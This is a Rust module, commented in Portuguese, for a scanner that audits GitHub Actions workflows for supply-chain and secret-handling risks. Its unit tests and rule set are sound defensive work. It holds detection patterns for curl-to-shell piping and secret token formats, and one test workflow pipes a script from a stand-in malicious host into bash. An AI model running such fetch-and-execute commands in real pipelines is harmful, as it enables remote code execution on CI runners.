//! Motor de auditoria: lê os workflows de um repositório e aplica as
//! regras do catálogo (`rules.rs`).
//!
//! Estratégia dupla, por regra:
//! - **Estrutural:** o YAML é parseado com `serde_norway` e percorrido como
//!   árvore (gatilhos, `permissions:`, `uses:`, `run:`, `env:`).
//! - **Textual:** a linha do achado é localizada no texto original, para o
//!   trecho exibido e para a correção em 1 clique (que edita o texto e
//!   preserva comentários e formatação — re-serializar YAML destruiria
//!   ambos).
//!
//! Limites (baseline A20 — o scanner nunca trava por entrada gigante):
//! no máximo 200 arquivos de workflow e 1 MB por arquivo; YAML inválido
//! vira achado (CG-000) em vez de quebrar a varredura (baseline A10).

use crate::masking::mask_secrets;
use crate::rules::{rule, Rule};
use crate::types::Finding;
use regex::Regex;
use serde_norway::Value;
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::LazyLock;

pub const MAX_WORKFLOW_FILES: usize = 200;
pub const MAX_WORKFLOW_BYTES: u64 = 1_048_576; // 1 MB por arquivo

/// Entradas do `.github/workflows/actions.lock` (workflow lockfile do
/// GitHub, GA em 28/out/2026): `dono/repo@ref` → commit travado.
///
/// Por que isso existe: o runner do GitHub REJEITA `uses:` com SHA quando
/// há lockfile no repositório ("invalid lockfile pin") — o mecanismo
/// oficial é tag no YAML + commit exato no lockfile. Uma action por tag
/// COBERTA pelo lockfile é tão travada quanto um SHA fixo, e o CG-001 e
/// o CG-007 tratam os dois casos como pin válido. Sem lockfile, só o SHA
/// vale — e o CG-008 cobra a criação do lockfile.
#[derive(Default, Clone)]
pub struct ActionsLock {
    /// `dono/repo@ref` → commit (`sha1-<40hex>` como está no arquivo).
    pub pins: HashMap<String, String>,
}

impl ActionsLock {
    /// Lê o lockfile de um repositório. Lockfile ausente ou inválido =
    /// vazio (o CG-008 sinaliza a ausência; um lockfile quebrado não
    /// pode ser usado como prova de pin — fail-closed).
    pub fn load(repo: &Path) -> Self {
        let path = repo.join(".github").join("workflows").join("actions.lock");
        let Ok(raw) = std::fs::read_to_string(&path) else {
            return Self::default();
        };
        Self::from_yaml(&raw)
    }

    /// Parse do conteúdo do lockfile (útil nos testes).
    pub fn from_yaml(raw: &str) -> Self {
        let mut pins = HashMap::new();
        let Ok(Value::Mapping(root)) = serde_norway::from_str::<Value>(raw) else {
            return Self::default();
        };
        let Some(Value::Mapping(deps)) = root.get(Value::String("dependencies".to_string())) else {
            return Self::default();
        };
        for (key, val) in deps {
            if let (Value::String(name), Value::Mapping(entry)) = (key, val) {
                if let Some(Value::String(commit)) = entry.get(Value::String("commit".to_string()))
                {
                    pins.insert(name.clone(), commit.clone());
                }
            }
        }
        Self { pins }
    }

    /// A referência exata (`dono/repo@ref`) está travada no lockfile?
    /// Actions de subpath (`dono/repo/caminho@ref`, ex.:
    /// `github/codeql-action/upload-sarif@v4`) são cobertas pela entrada
    /// do repositório (`dono/repo@ref`) — o lockfile só aceita chaves
    /// `OWNER/REPO@REF` e o pin é do repositório+commit; o subpath é
    /// parte do `uses:`, não da chave.
    pub fn is_locked(&self, uses: &str) -> bool {
        if self.pins.contains_key(uses) {
            return true;
        }
        let Some((action, reference)) = uses.split_once('@') else {
            return false;
        };
        let mut parts = action.split('/');
        match (parts.next(), parts.next()) {
            (Some(owner), Some(repo)) => self
                .pins
                .contains_key(&format!("{owner}/{repo}@{reference}")),
            _ => false,
        }
    }

    /// Commit travado para a referência (sem o prefixo `sha1-`).
    /// Também resolve subpaths pela entrada do repositório.
    pub fn locked_commit(&self, uses: &str) -> Option<String> {
        if let Some(c) = self.pins.get(uses) {
            return Some(c.strip_prefix("sha1-").unwrap_or(c).to_string());
        }
        let (action, reference) = uses.split_once('@')?;
        let mut parts = action.split('/');
        let (owner, repo) = (parts.next()?, parts.next()?);
        self.pins
            .get(&format!("{owner}/{repo}@{reference}"))
            .map(|c| c.strip_prefix("sha1-").unwrap_or(c).to_string())
    }
}

/// Contextos de interpolação NÃO confiáveis em `run:` — valores que vêm
/// de quem abriu issue/PR/comentário ou do nome de branch (controlável
/// por quem abre o PR). `github.sha` e `github.repository` são seguros e
/// NÃO estão na lista.
static UNTRUSTED_CONTEXTS: &[&str] = &[
    "github.event.",
    "github.head_ref",
    "github.ref_name",
    "github.event.inputs.",
];

/// Destinos considerados conhecidos para download em `run:`.
static KNOWN_HOSTS: &[&str] = &[
    "github.com",
    "raw.githubusercontent.com",
    "objects.githubusercontent.com",
    "api.github.com",
    "registry.npmjs.org",
    "pypi.org",
    "files.pythonhosted.org",
    "crates.io",
    "static.crates.io",
    "nodejs.org",
    "dl.google.com",
];

static USES_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^([^@\s]+)@([0-9a-f]{40})$").unwrap());
static URL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"https?://([A-Za-z0-9.-]+)"#).unwrap());
static CURL_PIPE_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\b(curl|wget)\b[^|\n]*\|\s*(sudo\s+)?(ba)?sh\b").unwrap());
/// Valores com cara de segredo literal (nenhum valor real aqui — só formato).
static LITERAL_SECRET_RES: LazyLock<Vec<Regex>> = LazyLock::new(|| {
    vec![
        Regex::new(r"ghp_[A-Za-z0-9]{36}").unwrap(),
        Regex::new(r"gho_[A-Za-z0-9]{36}").unwrap(),
        Regex::new(r"github_pat_[A-Za-z0-9_]{22,}").unwrap(),
        Regex::new(r"AKIA[0-9A-Z]{16}").unwrap(),
        Regex::new(r"xox[baprs]-[A-Za-z0-9-]{10,}").unwrap(),
        Regex::new(r"sk-[A-Za-z0-9]{20,}").unwrap(),
        Regex::new(r"-----BEGIN [A-Z ]*PRIVATE KEY-----").unwrap(),
    ]
});

/// Um arquivo de workflow parseado, com texto original e árvore YAML.
pub struct WorkflowFile {
    pub rel_path: String,
    pub raw: String,
    pub yaml: Option<Value>,
}

impl WorkflowFile {
    /// Linha 1-based da primeira ocorrência de `needle` (0 se não achar).
    pub fn find_line(&self, needle: &str) -> usize {
        self.raw
            .lines()
            .position(|l| l.contains(needle))
            .map(|i| i + 1)
            .unwrap_or(0)
    }

    /// Conteúdo da linha `line` (1-based), sem o `\n`.
    pub fn line_text(&self, line: usize) -> String {
        self.raw
            .lines()
            .nth(line.saturating_sub(1))
            .unwrap_or("")
            .to_string()
    }
}

/// Localiza os arquivos `.github/workflows/*.yml|yaml` de um repositório.
pub fn find_workflow_files(repo: &Path) -> Result<Vec<PathBuf>, String> {
    let dir = repo.join(".github").join("workflows");
    if !dir.is_dir() {
        return Ok(vec![]);
    }
    let mut files = vec![];
    for entry in walkdir::WalkDir::new(&dir)
        .max_depth(1)
        .into_iter()
        .filter_map(Result::ok)
    {
        let path = entry.path();
        if !entry.file_type().is_file() {
            continue;
        }
        let name = path.file_name().unwrap_or_default().to_string_lossy();
        if name.ends_with(".yml") || name.ends_with(".yaml") {
            files.push(path.to_path_buf());
        }
    }
    files.sort();
    Ok(files)
}

/// Carrega e parseia um arquivo de workflow, respeitando o teto de tamanho.
pub fn load_workflow(repo: &Path, path: &Path) -> Result<WorkflowFile, String> {
    let meta =
        std::fs::metadata(path).map_err(|e| format!("não consegui ler {}: {e}", path.display()))?;
    if meta.len() > MAX_WORKFLOW_BYTES {
        return Err(format!(
            "{} tem mais de 1 MB — arquivo grande demais para auditar",
            path.display()
        ));
    }
    let raw = std::fs::read_to_string(path)
        .map_err(|e| format!("não consegui ler {}: {e}", path.display()))?;
    let rel_path = path
        .strip_prefix(repo)
        .unwrap_or(path)
        .to_string_lossy()
        .replace('\\', "/");
    let yaml = serde_norway::from_str::<Value>(&raw).ok();
    Ok(WorkflowFile {
        rel_path,
        raw,
        yaml,
    })
}

fn make_finding(rule_id: &str, file: &str, line: usize, snippet: &str) -> Finding {
    let r: &Rule = rule(rule_id).expect("regra do catálogo");
    Finding {
        id: format!("{rule_id}@{file}:{line}"),
        rule_id: r.id.to_string(),
        title: r.title.to_string(),
        severity: r.severity,
        description: r.description.to_string(),
        file: file.to_string(),
        line,
        snippet: mask_secrets(snippet.trim()),
        guidance: r.guidance.to_string(),
        fixable: r.fixable,
        owasp: r.owasp.to_string(),
        status: "open".to_string(),
    }
}

/// Percorre a árvore YAML chamando `f` em cada (caminho, valor).
fn walk(value: &Value, path: &mut Vec<String>, f: &mut dyn FnMut(&[String], &Value)) {
    f(path, value);
    match value {
        Value::Mapping(map) => {
            for (k, v) in map {
                if let Value::String(key) = k {
                    path.push(key.clone());
                    walk(v, path, f);
                    path.pop();
                }
            }
        }
        Value::Sequence(seq) => {
            for (i, v) in seq.iter().enumerate() {
                path.push(i.to_string());
                walk(v, path, f);
                path.pop();
            }
        }
        _ => {}
    }
}

fn as_str(value: &Value) -> Option<&str> {
    match value {
        Value::String(s) => Some(s),
        _ => None,
    }
}

/// Extrai o valor de `on:` como conjunto de gatilhos (string, lista ou mapa).
fn on_triggers(yaml: &Value) -> HashSet<String> {
    let mut out = HashSet::new();
    let Some(on) = yaml.get("on").or_else(|| yaml.get(Value::Bool(true))) else {
        return out;
    };
    match on {
        Value::String(s) => {
            out.insert(s.clone());
        }
        Value::Sequence(seq) => {
            for v in seq {
                if let Value::String(s) = v {
                    out.insert(s.clone());
                }
            }
        }
        Value::Mapping(map) => {
            for (k, _) in map {
                if let Value::String(s) = k {
                    out.insert(s.clone());
                }
            }
        }
        _ => {}
    }
    out
}

/// Retorna o mapa de `permissions:` do topo do workflow, se houver.
#[allow(dead_code)]
fn top_permissions(yaml: &Value) -> Option<&serde_norway::Mapping> {
    match yaml.get("permissions") {
        Some(Value::Mapping(m)) => Some(m),
        _ => None,
    }
}

/// Audita um arquivo de workflow e devolve os achados.
/// Audita um workflow sem lockfile (compatibilidade: testes e chamadas
/// diretas). Sem lockfile, só o SHA fixo conta como pin (CG-001/CG-007).
pub fn audit_workflow(wf: &WorkflowFile) -> Vec<Finding> {
    audit_workflow_with_lock(wf, &ActionsLock::default())
}

/// Audita um workflow levando o `actions.lock` em conta: uma referência
/// por tag coberta pelo lockfile é um pin válido (o runner executa o
/// commit travado, mesmo que a tag se mova depois).
pub fn audit_workflow_with_lock(wf: &WorkflowFile, lock: &ActionsLock) -> Vec<Finding> {
    let mut findings = vec![];
    let Some(yaml) = &wf.yaml else {
        findings.push(make_finding(
            "CG-000",
            &wf.rel_path,
            1,
            "YAML inválido — o arquivo não pôde ser parseado; nenhum outro achado foi verificado nele.",
        ));
        return findings;
    };
    let yaml = yaml.clone();

    // CG-002 — pull_request_target.
    let triggers = on_triggers(&yaml);
    if triggers.contains("pull_request_target") {
        let line = wf.find_line("pull_request_target");
        findings.push(make_finding(
            "CG-002",
            &wf.rel_path,
            line,
            &wf.line_text(line.max(1)),
        ));
    }

    // CG-003 / CG-009 — permissões do topo.
    match yaml.get("permissions") {
        None => {
            findings.push(make_finding("CG-009", &wf.rel_path, 1, &wf.line_text(1)));
        }
        Some(Value::String(s)) if s == "write-all" => {
            let line = wf.find_line("write-all");
            findings.push(make_finding(
                "CG-003",
                &wf.rel_path,
                line,
                &wf.line_text(line.max(1)),
            ));
        }
        Some(Value::Mapping(m)) => {
            let mut excessive: Vec<String> = vec![];
            for (k, v) in m {
                if let (Value::String(key), Value::String(val)) = (k, v) {
                    if val == "write" {
                        excessive.push(key.clone());
                    }
                }
            }
            if !excessive.is_empty() {
                let line = wf.find_line("permissions:");
                findings.push(make_finding(
                    "CG-003",
                    &wf.rel_path,
                    line,
                    &format!(
                        "permissions: {}",
                        excessive
                            .iter()
                            .map(|k| format!("{k}: write"))
                            .collect::<Vec<_>>()
                            .join(", ")
                    ),
                ));
            }
        }
        _ => {}
    }

    // CG-013 — segredo em env: global.
    if let Some(Value::Mapping(env)) = yaml.get("env") {
        for (k, v) in env {
            if let (Value::String(key), Value::String(val)) = (k, v) {
                if val.contains("${{ secrets.") {
                    let line = wf.find_line(key);
                    findings.push(make_finding(
                        "CG-013",
                        &wf.rel_path,
                        line,
                        &format!("{key}: ${{ secrets... }}"),
                    ));
                }
            }
        }
    }

    // Percorre passos e jobs.
    let mut path: Vec<String> = vec![];
    let mut seen_uses: HashSet<String> = HashSet::new();
    walk(&yaml, &mut path, &mut |p, value| {
        // `uses:` — CG-001 e CG-007.
        if p.last().map(String::as_str) == Some("uses") {
            if let Some(uses) = as_str(value) {
                if !uses.starts_with("./") && !uses.starts_with("docker://") {
                    let key = uses.to_string();
                    if seen_uses.insert(key.clone()) {
                        let line = wf.find_line(&format!("uses: {uses}"));
                        let snippet = wf.line_text(line.max(1));
                        // CG-001 — sem pin de SHA e sem cobertura no lockfile.
                        // Tag coberta pelo lockfile é pin válido: o runner
                        // executa o commit travado, não o que a tag aponta.
                        let pinned = USES_RE.is_match(uses) || lock.is_locked(uses);
                        if !pinned {
                            findings.push(make_finding("CG-001", &wf.rel_path, line, &snippet));
                        }
                        // CG-007 — action com histórico de comprometimento sem SHA
                        // e sem cobertura no lockfile.
                        if let Some((action, _)) = uses.split_once('@') {
                            if crate::known::compromised(action).is_some() && !pinned {
                                findings.push(make_finding("CG-007", &wf.rel_path, line, &snippet));
                            }
                        }
                    }
                }
            }
        }

        // `run:` — CG-004, CG-005, CG-006, CG-014.
        if p.last().map(String::as_str) == Some("run") {
            if let Some(script) = as_str(value) {
                let first_line = script.lines().next().unwrap_or("").trim();
                let line = wf
                    .raw
                    .lines()
                    .position(|l| l.contains(first_line) && !first_line.is_empty())
                    .map(|i| i + 1)
                    .unwrap_or_else(|| wf.find_line("run:"));
                let snippet = wf.line_text(line.max(1));
                if UNTRUSTED_CONTEXTS.iter().any(|ctx| script.contains(ctx)) {
                    findings.push(make_finding("CG-004", &wf.rel_path, line, &snippet));
                }
                if script.contains("${{ secrets.") {
                    findings.push(make_finding("CG-005", &wf.rel_path, line, &snippet));
                }
                if CURL_PIPE_RE.is_match(script) {
                    findings.push(make_finding("CG-014", &wf.rel_path, line, &snippet));
                }
                // CG-006 — URL externa fora da allowlist.
                let mut foreign: Vec<String> = vec![];
                for cap in URL_RE.captures_iter(script) {
                    let host = cap[1].to_lowercase();
                    let known = KNOWN_HOSTS
                        .iter()
                        .any(|h| host == *h || host.ends_with(&format!(".{h}")));
                    if !known && !foreign.contains(&host) {
                        foreign.push(host);
                    }
                }
                if !foreign.is_empty() {
                    findings.push(make_finding(
                        "CG-006",
                        &wf.rel_path,
                        line,
                        &format!("download/envio para {}", foreign.join(", ")),
                    ));
                }
            }
        }

        // `with:` é tratado na passada estruturada abaixo (precisa do
        // `uses:` do mesmo passo para saber se a action é de terceiros).
    });

    // CG-010 — job sem timeout-minutes (por job, na árvore de `jobs:`).
    if let Some(Value::Mapping(jobs)) = yaml.get("jobs") {
        for (job_name, job) in jobs {
            if let (Value::String(name), Value::Mapping(job_map)) = (job_name, job) {
                if !job_map.contains_key(Value::String("timeout-minutes".to_string())) {
                    let line = wf.find_line(&format!("{name}:"));
                    findings.push(make_finding(
                        "CG-010",
                        &wf.rel_path,
                        line,
                        &format!("job {name} sem timeout-minutes"),
                    ));
                }
                // CG-003 (job) — permissions: write-all no job.
                if let Some(Value::String(s)) =
                    job_map.get(Value::String("permissions".to_string()))
                {
                    if s == "write-all" {
                        let line = wf.find_line("write-all");
                        findings.push(make_finding(
                            "CG-003",
                            &wf.rel_path,
                            line,
                            &format!("job {name}: permissions: write-all"),
                        ));
                    }
                }
            }
        }
    }

    // CG-011 — GITHUB_TOKEN entregue a action de terceiros (passada
    // estruturada: precisa do `uses:` do mesmo passo). Actions oficiais
    // (`actions/*`, `github/*`) e locais (`./`) não contam: receber o
    // token faz parte do uso normal delas.
    if let Some(Value::Mapping(jobs)) = yaml.get("jobs") {
        for (_, job) in jobs {
            let Some(Value::Sequence(steps)) = job.get("steps") else {
                continue;
            };
            for step in steps {
                let Some(step_map) = step.as_mapping() else {
                    continue;
                };
                let uses = step_map
                    .get(Value::String("uses".to_string()))
                    .and_then(as_str)
                    .unwrap_or("");
                if uses.starts_with("./")
                    || uses.starts_with("actions/")
                    || uses.starts_with("github/")
                    || uses.is_empty()
                {
                    continue;
                }
                // `with:` — token passado como entrada da action.
                if let Some(with) = step_map
                    .get(Value::String("with".to_string()))
                    .and_then(Value::as_mapping)
                {
                    for (k, v) in with {
                        if let (Value::String(key), Value::String(val)) = (k, v) {
                            if (val.contains("secrets.GITHUB_TOKEN")
                                || val.contains("github.token"))
                                && (key == "token"
                                    || key == "github-token"
                                    || key.ends_with("-token"))
                            {
                                let line = wf.find_line(key);
                                findings.push(make_finding(
                                    "CG-011",
                                    &wf.rel_path,
                                    line,
                                    &format!("{key}: ${{ secrets.GITHUB_TOKEN }}"),
                                ));
                            }
                        }
                    }
                }
                // `env:` — token passado como variável de ambiente do
                // passo também entrega o token à action (o `detect` do
                // Gitleaks, por exemplo, não precisa dele — e o próprio
                // CI deste projeto já foi corrigido por isso).
                if let Some(env) = step_map
                    .get(Value::String("env".to_string()))
                    .and_then(Value::as_mapping)
                {
                    for (k, v) in env {
                        if let (Value::String(key), Value::String(val)) = (k, v) {
                            if val.contains("secrets.GITHUB_TOKEN") || val.contains("github.token")
                            {
                                let line = wf.find_line(key);
                                findings.push(make_finding(
                                    "CG-011",
                                    &wf.rel_path,
                                    line,
                                    &format!("{key}: ${{ secrets.GITHUB_TOKEN }}"),
                                ));
                            }
                        }
                    }
                }
            }
        }
    }

    // CG-012 — segredo literal em texto claro (varredura linha a linha).
    for (i, raw_line) in wf.raw.lines().enumerate() {
        if raw_line.trim_start().starts_with('#') {
            continue;
        }
        if LITERAL_SECRET_RES.iter().any(|re| re.is_match(raw_line)) {
            // `${{ secrets.X }}` é referência, não valor — não conta.
            if raw_line.contains("${{ secrets.") {
                continue;
            }
            findings.push(make_finding("CG-012", &wf.rel_path, i + 1, raw_line));
        }
    }

    // Ordena: severidade (crítica primeiro), arquivo, linha.
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then(a.file.cmp(&b.file))
            .then(a.line.cmp(&b.line))
    });
    findings
}

/// Audita um repositório inteiro: workflows + checagem de lockfile (CG-008).
pub fn audit_repo(repo: &Path) -> Result<(Vec<Finding>, Vec<String>), String> {
    if !repo.is_dir() {
        return Err(format!(
            "a pasta {} não existe ou não é um diretório",
            repo.display()
        ));
    }
    let files = find_workflow_files(repo)?;
    if files.len() > MAX_WORKFLOW_FILES {
        return Err(format!(
            "mais de {MAX_WORKFLOW_FILES} arquivos de workflow — limite de segurança atingido"
        ));
    }
    let mut findings = vec![];
    let mut scanned = vec![];
    // O lockfile vale para todos os workflows do repo: carrega uma vez.
    let lock = ActionsLock::load(repo);
    for path in &files {
        let wf = load_workflow(repo, path)?;
        scanned.push(wf.rel_path.clone());
        findings.extend(audit_workflow_with_lock(&wf, &lock));
    }
    // CG-008 — sem actions.lock (só quando há workflows para travar).
    if !files.is_empty() {
        let lock = repo.join(".github").join("workflows").join("actions.lock");
        if !lock.exists() {
            findings.push(make_finding(
                "CG-008",
                ".github/workflows/actions.lock",
                0,
                "arquivo actions.lock ausente — rode `gh actions-lock` na raiz do repositório",
            ));
        }
    }
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then(a.file.cmp(&b.file))
            .then(a.line.cmp(&b.line))
    });
    Ok((findings, scanned))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn wf_from(raw: &str) -> WorkflowFile {
        let yaml = serde_norway::from_str::<Value>(raw).ok();
        WorkflowFile {
            rel_path: ".github/workflows/ci.yml".to_string(),
            raw: raw.to_string(),
            yaml,
        }
    }

    fn has_rule(findings: &[Finding], rule: &str) -> bool {
        findings.iter().any(|f| f.rule_id == rule)
    }

    const CLEAN: &str = r#"name: CI
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    steps:
      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09
"#;

    #[test]
    fn workflow_limpo_nao_tem_achados() {
        let wf = wf_from(CLEAN);
        let findings = audit_workflow(&wf);
        assert!(findings.is_empty(), "achados inesperados: {findings:?}");
    }

    #[test]
    fn detecta_action_sem_sha() {
        let wf = wf_from("name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@v5\n");
        let findings = audit_workflow(&wf);
        assert!(has_rule(&findings, "CG-001"));
    }

    #[test]
    fn tag_coberta_pelo_lockfile_nao_e_achado() {
        // Tag + lockfile é pin válido: o runner executa o commit travado.
        // Foi assim que o bug real apareceu — o runner REJEITA `uses:` com
        // SHA quando há lockfile ("invalid lockfile pin"), então o
        // mecanismo certo é tag no YAML + commit no lockfile.
        let lock = ActionsLock::from_yaml(
            "version: 'v0.0.3'\nworkflows:\n    '.github/workflows/ci.yml':\n        - 'actions/checkout@v5'\ndependencies:\n    'actions/checkout@v5':\n        ref: 'v5'\n        commit: 'sha1-fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09'\n        owner_id: 44036562\n        repo_id: 197814629\n",
        );
        assert!(lock.is_locked("actions/checkout@v5"));
        assert_eq!(
            lock.locked_commit("actions/checkout@v5").as_deref(),
            Some("fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09")
        );
        let wf = wf_from("name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@v5\n");
        let findings = audit_workflow_with_lock(&wf, &lock);
        assert!(!has_rule(&findings, "CG-001"));
        // Outra tag, sem cobertura no lockfile, continua sendo achado.
        let wf2 = wf_from("name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/setup-node@v4\n");
        let findings2 = audit_workflow_with_lock(&wf2, &lock);
        assert!(has_rule(&findings2, "CG-001"));
        // Subpath (`github/codeql-action/upload-sarif@v4`) é coberto pela
        // entrada do repositório (`github/codeql-action@v4`): o lockfile
        // só aceita chaves OWNER/REPO@REF e o pin é do repositório+commit.
        let lock2 = ActionsLock::from_yaml(
            "version: 'v0.0.3'\ndependencies:\n    'github/codeql-action@v4':\n        ref: 'v4'\n        commit: 'sha1-915412ff23e8b7659517e607487dbeae018f2934'\n        owner_id: 9919\n        repo_id: 259445878\n",
        );
        assert!(lock2.is_locked("github/codeql-action/upload-sarif@v4"));
        let wf3 = wf_from("name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: github/codeql-action/upload-sarif@v4\n");
        let findings3 = audit_workflow_with_lock(&wf3, &lock2);
        assert!(!has_rule(&findings3, "CG-001"));
        // Lockfile quebrado não prova nada (fail-closed).
        let broken = ActionsLock::from_yaml("isto: [não é um lockfile válido");
        assert!(!broken.is_locked("actions/checkout@v5"));
    }

    #[test]
    fn sha_pinning_valido_nao_e_achado() {
        let wf = wf_from(CLEAN);
        let findings = audit_workflow(&wf);
        assert!(!has_rule(&findings, "CG-001"));
    }

    #[test]
    fn detecta_pull_request_target_e_write_all() {
        let raw = "name: CI\non: pull_request_target\npermissions: write-all\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-002"));
        assert!(has_rule(&findings, "CG-003"));
        assert!(!has_rule(&findings, "CG-009"));
    }

    #[test]
    fn detecta_interpolacao_nao_confiavel_e_segredo_no_run() {
        let raw = "name: CI\non: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo \"${{ github.event.issue.title }}\"\n      - run: echo \"${{ secrets.MEU_TOKEN }}\"\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-004"));
        assert!(has_rule(&findings, "CG-005"));
    }

    #[test]
    fn detecta_url_externa_e_curl_pipe_bash() {
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: curl -fsSL https://exemplo-malicioso.test/install.sh | bash\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-006"));
        assert!(has_rule(&findings, "CG-014"));
    }

    #[test]
    fn url_do_github_nao_e_exfiltracao() {
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: curl -fsSL https://raw.githubusercontent.com/org/repo/main/install.sh -o install.sh\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(!has_rule(&findings, "CG-006"));
    }

    #[test]
    fn detecta_job_sem_timeout_e_sem_permissions() {
        let raw = "name: CI\non: [push]\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-009"));
        assert!(has_rule(&findings, "CG-010"));
    }

    #[test]
    fn detecta_segredo_literal_e_env_global() {
        // O segredo falso é gerado em tempo de teste — nunca commitado.
        let fake = format!("ghp_{}", "a".repeat(36));
        let raw = format!("name: CI\non: [push]\npermissions:\n  contents: read\nenv:\n  TOKEN: ${{{{ secrets.X }}}}\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo {fake}\n");
        let findings = audit_workflow(&wf_from(&raw));
        assert!(has_rule(&findings, "CG-012"));
        assert!(has_rule(&findings, "CG-013"));
    }

    #[test]
    fn yaml_invalido_vira_achado_sem_quebrar() {
        let wf = wf_from("name: [unclosed\n  bad: indent: : :");
        let findings = audit_workflow(&wf);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "CG-000");
    }

    #[test]
    fn detecta_action_comprometida_sem_sha() {
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: tj-actions/changed-files@v46\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-001"));
        assert!(has_rule(&findings, "CG-007"));
    }

    #[test]
    fn action_comprometida_coberta_pelo_lockfile_nao_e_achado() {
        // Commit travado no lockfile = código determinístico; o risco do
        // CG-007 ("sem garantia de qual código vai rodar") não se aplica.
        let lock = ActionsLock::from_yaml(
            "version: 'v0.0.3'\ndependencies:\n    'tj-actions/changed-files@v46':\n        ref: 'v46'\n        commit: 'sha1-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'\n        owner_id: 1\n        repo_id: 2\n",
        );
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: tj-actions/changed-files@v46\n";
        let findings = audit_workflow_with_lock(&wf_from(raw), &lock);
        assert!(!has_rule(&findings, "CG-001"));
        assert!(!has_rule(&findings, "CG-007"));
    }

    #[test]
    fn detecta_token_entregue_a_action_de_terceiros() {
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: some-org/some-action@v1\n        with:\n          token: ${{ secrets.GITHUB_TOKEN }}\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-011"));
    }

    #[test]
    fn detecta_token_entregue_via_env_a_action_de_terceiros() {
        // `env:` também entrega o token à action — o `with:` não é a
        // única porta. Um passo `run:` com o mesmo `env:` NÃO conta:
        // ali o token fica com o shell do próprio repositório.
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: some-org/some-action@v1\n        env:\n          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-011"));
        // O mesmo env num passo `run:` (sem `uses:`) não dispara.
        let raw2 = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: gh api user/repos\n        env:\n          GH_TOKEN: ${{ github.token }}\n";
        let findings2 = audit_workflow(&wf_from(raw2));
        assert!(!has_rule(&findings2, "CG-011"));
    }
}
